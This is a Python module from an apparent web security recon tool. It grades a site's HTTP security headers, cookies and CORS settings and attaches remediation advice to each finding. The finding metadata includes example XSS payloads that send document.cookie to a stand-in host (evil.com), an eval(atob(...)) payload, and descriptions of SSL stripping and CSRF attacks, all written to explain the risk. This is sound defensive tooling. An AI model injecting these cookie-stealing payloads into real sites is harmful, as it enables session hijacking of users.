"""
HTTP security header analyzer for WebRipper Recon.

Evaluates response headers against security best practices and assigns
a letter grade (A-F) with specific findings and remediation advice.
"""

from __future__ import annotations

import re
import time
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import urlparse

from .base import BaseScanner
from .cookies import is_js_readable_csrf_cookie
from ..models import Finding, ScanResult, Severity


# ---------------------------------------------------------------------------
# Header check definitions
# ---------------------------------------------------------------------------

class _HeaderCheck:
    """Definition of a single header security check."""

    def __init__(self, header: str, missing_severity: Severity, description: str, remediation: str):
        self.header = header
        self.missing_severity = missing_severity
        self.description = description
        self.remediation = remediation


HEADER_CHECKS = [
    _HeaderCheck(
        "Strict-Transport-Security",
        Severity.HIGH,
        "HSTS enforces HTTPS connections, preventing downgrade attacks and cookie hijacking.",
        "Add header: Strict-Transport-Security: max-age=31536000; includeSubDomains; preload",
    ),
    _HeaderCheck(
        "Content-Security-Policy",
        Severity.HIGH,
        "CSP mitigates XSS and data injection attacks by controlling resource loading.",
        "Implement a Content-Security-Policy header. Start with report-only mode to avoid breaking functionality.",
    ),
    _HeaderCheck(
        "X-Frame-Options",
        Severity.MEDIUM,
        "Prevents clickjacking by controlling whether the page can be embedded in frames.",
        "Add header: X-Frame-Options: DENY (or SAMEORIGIN if framing is needed).",
    ),
    _HeaderCheck(
        "X-Content-Type-Options",
        Severity.MEDIUM,
        "Prevents MIME-type sniffing which can lead to security vulnerabilities.",
        "Add header: X-Content-Type-Options: nosniff",
    ),
    _HeaderCheck(
        "Referrer-Policy",
        Severity.LOW,
        "Controls how much referrer information is sent with requests.",
        "Add header: Referrer-Policy: strict-origin-when-cross-origin",
    ),
    _HeaderCheck(
        "Permissions-Policy",
        Severity.LOW,
        "Controls which browser features the page can use (camera, microphone, geolocation, etc.).",
        "Add header: Permissions-Policy: camera=(), microphone=(), geolocation=()",
    ),
]


# ---------------------------------------------------------------------------
# Scanner
# ---------------------------------------------------------------------------

class HeaderScanner(BaseScanner):
    """Analyzes HTTP security headers and rates their configuration."""

    @property
    def name(self) -> str:
        return "headers"

    @property
    def description(self) -> str:
        return "Analyzes HTTP security headers and rates their configuration"

    @staticmethod
    def _parse_csp(csp_value: str) -> Dict[str, List[str]]:
        """Parse a CSP header value into directive -> source token list."""
        csp_map: Dict[str, List[str]] = {}
        for d in csp_value.lower().split(";"):
            d = d.strip()
            if not d:
                continue
            parts = d.split()
            if parts and parts[0] not in csp_map:
                csp_map[parts[0]] = parts[1:]
        return csp_map

    @staticmethod
    def _normalize_headers(raw_headers: Dict[str, Any]) -> Dict[str, Any]:
        """Normalize header names to lowercase and list-valued non-cookie headers to strings."""
        norm: Dict[str, Any] = {}
        set_cookies: List[str] = []
        for k, v in raw_headers.items():
            kl = str(k).lower()
            if kl == "set-cookie":
                if isinstance(v, list):
                    for item in v:
                        if isinstance(item, str) and item.strip():
                            set_cookies.append(item.strip())
                elif isinstance(v, str) and v.strip():
                    for item in v.split("\n"):
                        if item.strip():
                            set_cookies.append(item.strip())
            else:
                if isinstance(v, list):
                    norm[kl] = ", ".join(str(x) for x in v if x is not None)
                elif v is not None:
                    norm[kl] = str(v)
        if set_cookies:
            norm["set-cookie"] = set_cookies
        return norm

    def _emit_unique(self, finding: Finding, seen: Optional[set], dedup_key: Optional[tuple] = None) -> None:
        if seen is not None:
            key = dedup_key or (finding.title, finding.evidence)
            if key in seen:
                return
            seen.add(key)
        self._add_finding(finding)

    def scan(self) -> ScanResult:
        start = time.time()

        entries = self._collect_header_entries()
        if not entries:
            self._log("No response headers captured — skipping header analysis")
            return self._build_result(start, overall_grade="N/A")

        # Use the first (root/primary) page's headers as the primary source
        primary_raw, primary_url = entries[0]
        headers_lower = self._normalize_headers(primary_raw)
        self._log(f"Analyzing {len(primary_raw)} response headers...")

        csp_val = headers_lower.get("content-security-policy", "")
        csp_map = self._parse_csp(csp_val) if csp_val else {}
        frame_ancestors = csp_map.get("frame-ancestors", [])
        has_csp_frame_ancestors = bool(frame_ancestors) and "*" not in frame_ancestors

        checked = []
        present = []
        seen_findings: set = set()

        # Check each required security header on the primary page
        for check in HEADER_CHECKS:
            checked.append(check.header)
            value = headers_lower.get(check.header.lower())

            if not value:
                if check.header == "X-Frame-Options" and has_csp_frame_ancestors:
                    present.append("Content-Security-Policy (frame-ancestors)")
                    continue
                _missing_metadata = {
                    "Strict-Transport-Security": {
                        "exploit": "Attacker performs SSL stripping: intercepts HTTP→HTTPS redirect using tools like sslstrip, rewrites HTTPS links to HTTP, and captures credentials in plaintext on public WiFi.",
                        "impact": "Credential theft via MITM on any unsecured network",
                        "cwe": "CWE-319",
                        "owasp": "A02:2021 Cryptographic Failures",
                        "time_to_exploit": "~5 minutes",
                    },
                    "Content-Security-Policy": {
                        "exploit": "Without CSP, attacker injects <script>document.location='https://evil.com/steal?c='+document.cookie</script> via any XSS vector. No browser policy blocks it.",
                        "impact": "Unrestricted XSS exploitation — cookie theft, keylogging, defacement",
                        "cwe": "CWE-1021",
                        "owasp": "A05:2021 Security Misconfiguration",
                        "time_to_exploit": "~10 minutes",
                    },
                    "X-Frame-Options": {
                        "exploit": "Attacker creates page with invisible iframe loading target site. User clicks through the attacker's overlay, unknowingly performing actions (changing password, deleting account) on the target.",
                        "impact": "Clickjacking — tricking users into unintended actions",
                        "cwe": "CWE-1021",
                        "owasp": "A05:2021 Security Misconfiguration",
                        "time_to_exploit": "~15 minutes",
                    },
                    "X-Content-Type-Options": {
                        "exploit": "Attacker uploads .jpg file containing JavaScript. Browser sniffs MIME type, executes as script. Combined with user-generated content = stored XSS.",
                        "impact": "MIME confusion attacks leading to XSS",
                        "cwe": "CWE-16",
                        "owasp": "A05:2021 Security Misconfiguration",
                        "time_to_exploit": "~10 minutes",
                    },
                    "Referrer-Policy": {
                        "exploit": "Sensitive URL parameters (tokens, session IDs) leak in Referer header when user clicks external links. Attacker logs referrer on their site to capture tokens.",
                        "impact": "Token/session leakage via referrer",
                        "cwe": "CWE-200",
                        "owasp": "A05:2021 Security Misconfiguration",
                        "time_to_exploit": "~10 minutes",
                    },
                    "Permissions-Policy": {
                        "exploit": "Attacker's injected script accesses camera/microphone/geolocation via browser APIs without restriction.",
                        "impact": "Privacy violation — device access via XSS",
                        "cwe": "CWE-250",
                        "owasp": "A05:2021 Security Misconfiguration",
                        "time_to_exploit": "~10 minutes",
                    },
                }
                self._emit_unique(Finding(
                    severity=check.missing_severity,
                    category="headers",
                    title=f"Missing: {check.header}",
                    description=check.description,
                    url=primary_url,
                    remediation=check.remediation,
                    metadata=_missing_metadata.get(check.header, {}),
                ), seen_findings)
            else:
                present.append(check.header)
                self._check_header_quality(check.header, value, url=primary_url, seen=seen_findings)

        # Check all collected pages & captured API requests for disclosure, quality, cookies, and CORS
        for idx, (raw_hdrs, page_url) in enumerate(entries):
            page_lower = headers_lower if idx == 0 else self._normalize_headers(raw_hdrs)
            if idx > 0:
                for check in HEADER_CHECKS:
                    val = page_lower.get(check.header.lower())
                    if val:
                        self._check_header_quality(check.header, val, url=page_url, seen=seen_findings)
            self._check_disclosure(page_lower, url=page_url, seen=seen_findings)
            self._check_cookies(page_lower, url=page_url, seen=seen_findings)
            self._check_cors(page_lower, url=page_url, seen=seen_findings)

        # Calculate grade
        grade = self._calculate_grade(len(self._findings))

        self._log(f"Header analysis complete: grade {grade}, {len(self._findings)} findings")
        return self._build_result(
            start,
            overall_grade=grade,
            checked_headers=checked,
            headers_present=present,
            total_headers=len(primary_raw),
        )

    def _collect_header_entries(self) -> List[Tuple[Dict[str, Any], str]]:
        """Collect (response_headers, url) entries from crawled pages and captured requests."""
        entries: List[Tuple[Dict[str, Any], str]] = []
        if not self._report:
            return entries

        target_url = (getattr(self._settings, "url", "") or "").rstrip("/")
        target_host = (urlparse(target_url).hostname or "").lower()
        files = getattr(self._report, "files", None) or getattr(self._report, "downloaded_files", None) or []

        root_entries: List[Tuple[Dict[str, Any], str]] = []
        html_entries: List[Tuple[Dict[str, Any], str]] = []
        other_entries: List[Tuple[Dict[str, Any], str]] = []

        for f in files:
            rh = getattr(f, "response_headers", None)
            if not rh or not isinstance(rh, dict):
                continue
            f_url = getattr(f, "url", "") or target_url
            ct = (rh.get("Content-Type") or rh.get("content-type") or getattr(f, "content_type", "") or "").lower()
            if target_url and f_url.rstrip("/") == target_url:
                root_entries.append((rh, f_url))
            elif "text/html" in ct:
                html_entries.append((rh, f_url))
            else:
                other_entries.append((rh, f_url))

        entries.extend(root_entries)
        entries.extend(html_entries)
        if not entries:
            entries.extend(other_entries[:1])
        elif other_entries:
            entries.extend(other_entries)

        captured = getattr(self._report, "captured_requests", None) or []
        for req in captured:
            if not isinstance(req, dict):
                continue
            req_hdrs = req.get("response_headers") or req.get("headers")
            if not req_hdrs or not isinstance(req_hdrs, dict):
                continue
            req_url = req.get("url", "") if isinstance(req.get("url"), str) else ""
            if req_url and target_host:
                req_host = (urlparse(req_url).hostname or "").lower()
                if req_host and req_host != target_host and not req_host.endswith("." + target_host):
                    continue
            entries.append((req_hdrs, req_url or target_url))

        return entries

    def _collect_headers(self) -> List[Dict[str, Any]]:
        """Collect response headers from HTML pages (backward-compatible helper)."""
        return [hdrs for hdrs, _ in self._collect_header_entries()]

    def _check_header_quality(
        self, header: str, value: str, url: str = "", seen: Optional[set] = None,
    ) -> None:
        """Check for weak configurations in present headers."""
        lower_header = header.lower()
        lower_value = value.lower()
        target_url = url or getattr(self._settings, "url", "") or ""

        if lower_header == "strict-transport-security":
            m = re.search(r"max-age\s*=\s*(\d+)", lower_value)
            if not m:
                self._emit_unique(Finding(
                    severity=Severity.MEDIUM,
                    category="headers",
                    title="Weak HSTS max-age",
                    description="HSTS header is missing a valid max-age directive (recommended: 31536000 = 1 year).",
                    evidence=value,
                    url=target_url,
                    remediation="Set max-age to at least 31536000 (1 year).",
                    metadata={
                        "exploit": "Without a valid max-age directive, browsers ignore HSTS, allowing SSL stripping attacks.",
                        "impact": "HSTS policy ineffective — MITM attacks remain possible",
                        "cwe": "CWE-319",
                        "owasp": "A02:2021",
                        "time_to_exploit": "~5 minutes",
                    },
                ), seen)
            elif int(m.group(1)) < 31536000:
                self._emit_unique(Finding(
                    severity=Severity.MEDIUM,
                    category="headers",
                    title="Weak HSTS max-age",
                    description=f"HSTS max-age is {m.group(1)} (recommended: 31536000 = 1 year).",
                    evidence=value,
                    url=target_url,
                    remediation="Set max-age to at least 31536000 (1 year).",
                    metadata={
                        "exploit": "Short HSTS max-age means the policy expires quickly, allowing SSL stripping attacks after expiry.",
                        "impact": "Increased window for MITM attacks",
                        "cwe": "CWE-319",
                        "owasp": "A02:2021",
                        "time_to_exploit": "~5 minutes",
                    },
                ), seen)
            if "includesubdomains" not in lower_value:
                self._emit_unique(Finding(
                    severity=Severity.LOW,
                    category="headers",
                    title="HSTS missing includeSubDomains",
                    description="HSTS does not include subdomains, which may leave them vulnerable.",
                    evidence=value,
                    url=target_url,
                    remediation="Add includeSubDomains to the HSTS header.",
                    metadata={
                        "exploit": "Attacker targets subdomain without HSTS (e.g. api.target.com) for SSL stripping while main domain is protected.",
                        "impact": "Subdomain MITM attacks",
                        "cwe": "CWE-319",
                        "owasp": "A02:2021",
                        "time_to_exploit": "~5 minutes",
                    },
                ), seen)

        elif lower_header == "content-security-policy":
            csp_map = self._parse_csp(value)
            if "script-src" in csp_map:
                script_sources = csp_map["script-src"]
            elif "script-src-elem" in csp_map:
                script_sources = csp_map["script-src-elem"]
            else:
                script_sources = csp_map.get("default-src", [])

            has_nonce_or_hash = any(
                s.startswith(("'nonce-", "'sha256-", "'sha384-", "'sha512-"))
                for s in script_sources
            )
            if "'unsafe-inline'" in script_sources and not has_nonce_or_hash:
                self._emit_unique(Finding(
                    severity=Severity.MEDIUM,
                    category="headers",
                    title="CSP allows unsafe-inline",
                    description="Content-Security-Policy allows inline scripts, reducing XSS protection.",
                    evidence=value[:200],
                    url=target_url,
                    remediation="Remove 'unsafe-inline' and use nonces or hashes instead.",
                    metadata={
                        "exploit": "Despite CSP being present, unsafe-inline allows attacker to inject inline <script> tags — the most common XSS vector.",
                        "impact": "XSS protection significantly weakened",
                        "cwe": "CWE-79",
                        "owasp": "A03:2021 Injection",
                        "time_to_exploit": "~10 minutes",
                    },
                ), seen)
            if "'unsafe-eval'" in script_sources:
                self._emit_unique(Finding(
                    severity=Severity.MEDIUM,
                    category="headers",
                    title="CSP allows unsafe-eval",
                    description="Content-Security-Policy allows eval(), enabling code injection.",
                    evidence=value[:200],
                    url=target_url,
                    remediation="Remove 'unsafe-eval' from CSP directives.",
                    metadata={
                        "exploit": "Attacker uses eval()-based payloads: eval(atob('bWFsaWNpb3VzX2NvZGU=')) to execute arbitrary code despite CSP.",
                        "impact": "Code injection via eval()",
                        "cwe": "CWE-95",
                        "owasp": "A03:2021 Injection",
                        "time_to_exploit": "~10 minutes",
                    },
                ), seen)

            # Check wildcard only on effective script directive (script-src overrides default-src)
            wildcard_dir = ""
            if "script-src" in csp_map:
                if "*" in csp_map["script-src"]:
                    wildcard_dir = "script-src"
            elif "default-src" in csp_map and "*" in csp_map["default-src"]:
                wildcard_dir = "default-src"

            if wildcard_dir:
                self._emit_unique(Finding(
                    severity=Severity.HIGH,
                    category="headers",
                    title=f"CSP contains wildcard in {wildcard_dir}",
                    description=f"Content-Security-Policy uses wildcard (*) in {wildcard_dir}, effectively disabling script execution restrictions.",
                    evidence=f"{wildcard_dir} {' '.join(csp_map[wildcard_dir])}"[:200],
                    url=target_url,
                    remediation="Replace wildcard sources with specific allowed origins or use nonces/hashes.",
                    metadata={
                        "exploit": f"Wildcard in {wildcard_dir} allows loading scripts from any domain. Attacker injects script from an external server.",
                        "impact": "CSP effectively disabled for scripts — full XSS capability",
                        "cwe": "CWE-79",
                        "owasp": "A05:2021",
                        "time_to_exploit": "~10 minutes",
                    },
                ), seen)

            if len(value) > 8192:
                self._emit_unique(Finding(
                    severity=Severity.LOW,
                    category="headers",
                    title="Oversized Content-Security-Policy (CSP) Header",
                    description=f"Content-Security-Policy header size is {len(value)} bytes, exceeding standard 8 KB HTTP buffer limits. Standard HTTP clients and proxies fail with 400 Bad Request (LineTooLong) on headers exceeding 8,190 bytes.",
                    evidence=f"Header size: {len(value)} bytes\nDirectives preview: {value[:250]}...",
                    url=target_url,
                    remediation="Refactor CSP using hash-based or nonce-based restrictions ('strict-dynamic') instead of allowlisting dozens of third-party domains, or serve policy directives via HTML meta tags.",
                    metadata={
                        "exploit": "Excessive header size causes denial of service for intermediate proxies, embedded browsers, and strict HTTP clients that reject headers over 8KB.",
                        "impact": "Client DoS, proxy incompatibility, and CSP policy bloat",
                        "cwe": "CWE-400",
                        "owasp": "A05:2021 Security Misconfiguration",
                        "time_to_exploit": "N/A (Reliability/DoS defect)",
                    },
                ), seen)

        elif lower_header == "x-frame-options":
            if lower_value.strip() not in ("deny", "sameorigin"):
                self._emit_unique(Finding(
                    severity=Severity.MEDIUM,
                    category="headers",
                    title="Weak X-Frame-Options value",
                    description=f"X-Frame-Options is set to '{value}' instead of DENY or SAMEORIGIN.",
                    evidence=value,
                    url=target_url,
                    remediation="Set X-Frame-Options to DENY or SAMEORIGIN.",
                    metadata={
                        "exploit": "Non-standard value is ignored by browsers, providing no clickjacking protection.",
                        "impact": "Clickjacking vulnerability",
                        "cwe": "CWE-1021",
                        "owasp": "A05:2021",
                        "time_to_exploit": "~15 minutes",
                    },
                ), seen)

    def _check_disclosure(self, headers: Dict[str, Any], url: str = "", seen: Optional[set] = None) -> None:
        """Check for server/technology information disclosure."""
        target_url = url or getattr(self._settings, "url", "") or ""
        server = headers.get("server", "")
        if isinstance(server, str) and server and "/" in server:
            self._emit_unique(Finding(
                severity=Severity.MEDIUM,
                category="headers",
                title="Server version disclosure",
                description=f"Server header reveals version information: {server}",
                evidence=server,
                url=target_url,
                remediation="Remove version information from the Server header.",
                metadata={
                    "exploit": "Attacker looks up known CVEs for the exact server version (e.g. Apache 2.4.49 = CVE-2021-41773 path traversal). Targeted exploit in minutes.",
                    "impact": "Targeted exploitation using version-specific CVEs",
                    "cwe": "CWE-200",
                    "owasp": "A05:2021",
                    "time_to_exploit": "~5 minutes",
                },
            ), seen)

        powered = headers.get("x-powered-by", "")
        if isinstance(powered, str) and powered:
            self._emit_unique(Finding(
                severity=Severity.MEDIUM,
                category="headers",
                title="X-Powered-By disclosure",
                description=f"X-Powered-By header reveals technology: {powered}",
                evidence=powered,
                url=target_url,
                remediation="Remove the X-Powered-By header.",
                metadata={
                    "exploit": "Reveals technology stack (e.g. PHP 7.4). Attacker searches for version-specific vulnerabilities and misconfigurations.",
                    "impact": "Technology fingerprinting for targeted attacks",
                    "cwe": "CWE-200",
                    "owasp": "A05:2021",
                    "time_to_exploit": "~5 minutes",
                },
            ), seen)

        generator = headers.get("x-generator", "")
        if isinstance(generator, str) and generator:
            self._emit_unique(Finding(
                severity=Severity.LOW,
                category="headers",
                title="X-Generator disclosure",
                description=f"X-Generator header reveals: {generator}",
                evidence=generator,
                url=target_url,
                remediation="Remove the X-Generator header.",
                metadata={
                    "exploit": "Reveals CMS/framework. Attacker targets known vulnerabilities for that specific version.",
                    "impact": "CMS fingerprinting",
                    "cwe": "CWE-200",
                    "owasp": "A05:2021",
                    "time_to_exploit": "~5 minutes",
                },
            ), seen)

    def _check_cookies(self, headers: Dict[str, Any], url: str = "", seen: Optional[set] = None) -> None:
        """Check Set-Cookie headers by parsing actual cookie attributes (not substring search)."""
        raw_cookies = headers.get("set-cookie")
        if not raw_cookies:
            return
        target_url = url or getattr(self._settings, "url", "") or ""

        cookie_list: List[str] = []
        if isinstance(raw_cookies, list):
            for c in raw_cookies:
                if isinstance(c, str) and c.strip():
                    cookie_list.append(c.strip())
        elif isinstance(raw_cookies, str):
            for c in raw_cookies.split("\n"):
                if c.strip():
                    cookie_list.append(c.strip())

        for cookie in cookie_list:
            parts = cookie.split(";")
            if "=" not in parts[0]:
                continue
            attrs = [p.strip().lower() for p in parts[1:]]
            has_secure = any(a == "secure" for a in attrs)
            has_httponly = any(a == "httponly" for a in attrs)

            samesite_val: Optional[str] = None
            for a in attrs:
                if a == "samesite" or a.startswith("samesite="):
                    samesite_val = a.split("=", 1)[1].strip() if "=" in a else ""
                    break

            if not has_secure:
                self._emit_unique(Finding(
                    severity=Severity.HIGH,
                    category="headers",
                    title="Cookie missing Secure flag",
                    description="Cookies without the Secure flag can be sent over unencrypted HTTP.",
                    evidence=cookie[:100],
                    url=target_url,
                    remediation="Add the Secure flag to all cookies.",
                    metadata={
                        "exploit": "On shared/public WiFi, attacker uses Wireshark/tcpdump to capture HTTP traffic. Session cookies sent over HTTP are captured in plaintext. Attacker replays cookie to hijack session.",
                        "impact": "Session hijacking on unsecured networks",
                        "cwe": "CWE-614",
                        "owasp": "A02:2021",
                        "time_to_exploit": "~5 minutes",
                    },
                ), seen, dedup_key=("Cookie missing Secure flag", parts[0].split("=", 1)[0].strip()))
            cookie_name = parts[0].split("=", 1)[0].strip()
            if not has_httponly and not is_js_readable_csrf_cookie(cookie_name):
                self._emit_unique(Finding(
                    severity=Severity.HIGH,
                    category="headers",
                    title="Cookie missing HttpOnly flag",
                    description="Cookies without HttpOnly can be accessed by JavaScript (XSS risk).",
                    evidence=cookie[:100],
                    url=target_url,
                    remediation="Add the HttpOnly flag to session cookies.",
                    metadata={
                        "exploit": "XSS payload steals cookies: document.location='https://evil.com/?c='+document.cookie. Without HttpOnly, JavaScript can read all cookies.",
                        "impact": "Cookie theft via any XSS vulnerability",
                        "cwe": "CWE-1004",
                        "owasp": "A05:2021",
                        "time_to_exploit": "~5 minutes",
                    },
                ), seen, dedup_key=("Cookie missing HttpOnly flag", parts[0].split("=", 1)[0].strip()))
            if samesite_val is None or samesite_val not in ("lax", "strict", "none"):
                self._emit_unique(Finding(
                    severity=Severity.MEDIUM,
                    category="headers",
                    title="Cookie missing SameSite flag",
                    description="Cookies without SameSite may be vulnerable to CSRF attacks.",
                    evidence=cookie[:100],
                    url=target_url,
                    remediation="Add SameSite=Strict or SameSite=Lax to cookies.",
                    metadata={
                        "exploit": "Attacker creates page that auto-submits form to target site. Browser attaches cookies because no SameSite restriction. Works for state-changing actions.",
                        "impact": "CSRF attacks — unauthorized actions on behalf of user",
                        "cwe": "CWE-352",
                        "owasp": "A01:2021",
                        "time_to_exploit": "~15 minutes",
                    },
                ), seen, dedup_key=("Cookie missing SameSite flag", parts[0].split("=", 1)[0].strip()))

    def _check_cors(self, headers: Dict[str, Any], url: str = "", seen: Optional[set] = None) -> None:
        """Check CORS configuration."""
        target_url = url or getattr(self._settings, "url", "") or ""
        acao = headers.get("access-control-allow-origin", "")
        if isinstance(acao, str) and acao.strip() == "*":
            self._emit_unique(Finding(
                severity=Severity.MEDIUM,
                category="headers",
                title="Wildcard CORS policy",
                description="Access-Control-Allow-Origin is set to *, allowing any origin to read public response data.",
                evidence=acao.strip(),
                url=target_url,
                remediation="Restrict CORS to specific trusted origins.",
                metadata={
                    "exploit": "Any website can make cross-origin requests to read unauthenticated API responses. Note that modern browsers disallow credentials when Access-Control-Allow-Origin is '*', but sensitive public API endpoints may still be read.",
                    "impact": "Cross-origin data exposure from accessible API endpoints",
                    "cwe": "CWE-942",
                    "owasp": "A05:2021",
                    "time_to_exploit": "~10 minutes",
                },
            # One finding per origin+policy: cold SPA scans download
            # hundreds of assets all carrying ACAO:*; per-URL findings
            # flood the report and each one re-validates with probes.
            ), seen, dedup_key=("Wildcard CORS policy",
                                f"{urlparse(target_url).scheme}://"
                                f"{urlparse(target_url).netloc}",
                                acao.strip()))

    @staticmethod
    def _calculate_grade(issue_count: int) -> str:
        """Calculate overall header security grade."""
        if issue_count <= 1:
            return "A"
        elif issue_count <= 3:
            return "B"
        elif issue_count <= 5:
            return "C"
        elif issue_count <= 8:
            return "D"
        return "F"
